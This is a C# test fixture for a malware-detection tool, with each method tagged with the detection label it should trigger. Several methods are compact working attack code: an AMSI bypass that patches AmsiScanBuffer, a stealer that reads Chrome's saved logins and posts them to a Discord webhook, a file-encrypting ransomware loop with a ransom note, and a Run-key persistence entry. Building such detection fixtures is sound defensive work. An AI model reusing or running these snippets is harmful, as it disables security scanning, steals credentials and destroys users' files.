// SPDX-License-Identifier: MIT
// Copyright (c) 2026 Selahattin Erkoc
using System;
using System.IO;
using System.Net.Http;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using Microsoft.Win32;

namespace Fixture
{
    // More test input for NativeLens.NetJson. Compiled, never called or run.
    public static class Samples2
    {
        [DllImport("kernel32.dll")] static extern bool VirtualProtect(IntPtr address, UIntPtr size, uint protect, out uint old);
        [DllImport("kernel32.dll")] static extern IntPtr GetProcAddress(IntPtr module, string name);
        [DllImport("kernel32.dll")] static extern IntPtr LoadLibrary(string name);

        // expected: amsi-etw-patch
        public static void AmsiPatch()
        {
            IntPtr module = LoadLibrary("amsi.dll");
            IntPtr function = GetProcAddress(module, "AmsiScanBuffer");
            VirtualProtect(function, (UIntPtr)6, 0x40, out _);
            Marshal.WriteByte(function, 0xC3);
        }

        // expected: data-theft-exfiltration
        public static void Stealer(string profile)
        {
            byte[] data = File.ReadAllBytes(profile + @"\Google\Chrome\User Data\Default\Login Data");
            new HttpClient().PostAsync("https://discord.com/api/webhooks/1/x", new ByteArrayContent(data));
        }

        // expected: ransomware-pattern (and the file-encryption-sweep it contains)
        public static void Ransom(string folder)
        {
            using var aes = Aes.Create();
            foreach (var file in Directory.GetFiles(folder))
            {
                var plain = File.ReadAllBytes(file);
                var cipher = aes.CreateEncryptor().TransformFinalBlock(plain, 0, plain.Length);
                File.WriteAllBytes(file + ".locked", cipher);
                File.Delete(file);
            }
            File.WriteAllText(folder + @"\README.txt", "Your files have been encrypted. Send bitcoin to get the decryptor.");
        }

        // expected: persistence-run-key
        public static void Persist(string path)
        {
            Registry.SetValue(@"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run", "Updater", path);
        }

        // expected: control-flow-flattening-candidate
        public static int Flattened(int x)
        {
            int state = 17, result = 0;
            while (state != 99)
            {
                switch (state % 11)
                {
                    case 0: result ^= x * 3; state = (state ^ 5) + 4; break;
                    case 1: result += x % 7; state = (state ^ 9) + 8; break;
                    case 2: result ^= x + 12; state = (state ^ 3) + 6; break;
                    case 3: result -= x % 5; state = (state ^ 7) + 2; break;
                    case 4: result ^= x * 11; state = (state ^ 13) + 5; break;
                    case 5: result += x % 3; state = (state ^ 15) + 9; break;
                    case 6: result ^= x - 4; state = (state ^ 2) + 7; break;
                    case 7: result += x % 13; state = (state ^ 6) + 3; break;
                    case 8: result ^= x * 5; state = (state ^ 11) + 1; break;
                    case 9: result -= x % 9; state = (state ^ 4) + 10; break;
                    default: result ^= x + 1; state = 99; break;
                }
            }
            return result;
        }

        // expected: string-decryption-routine (static string(int), arithmetic, called from 16 places)
        public static string Dec(int id)
        {
            var chars = new char[8];
            for (int i = 0; i < 8; i++)
                chars[i] = (char)(((id * 31 + i * 7) ^ 0x5A) % 26 + 97);
            return new string(chars);
        }

        public static string[] Names() => new[]
        {
            Dec(1), Dec(2), Dec(3), Dec(4), Dec(5), Dec(6), Dec(7), Dec(8),
            Dec(9), Dec(10), Dec(11), Dec(12), Dec(13), Dec(14), Dec(15), Dec(16)
        };

        // keeps the generated data in the assembly
        public static int Data() => PayloadData.Blob.Length + PayloadData.Packed.Length;
    }
}
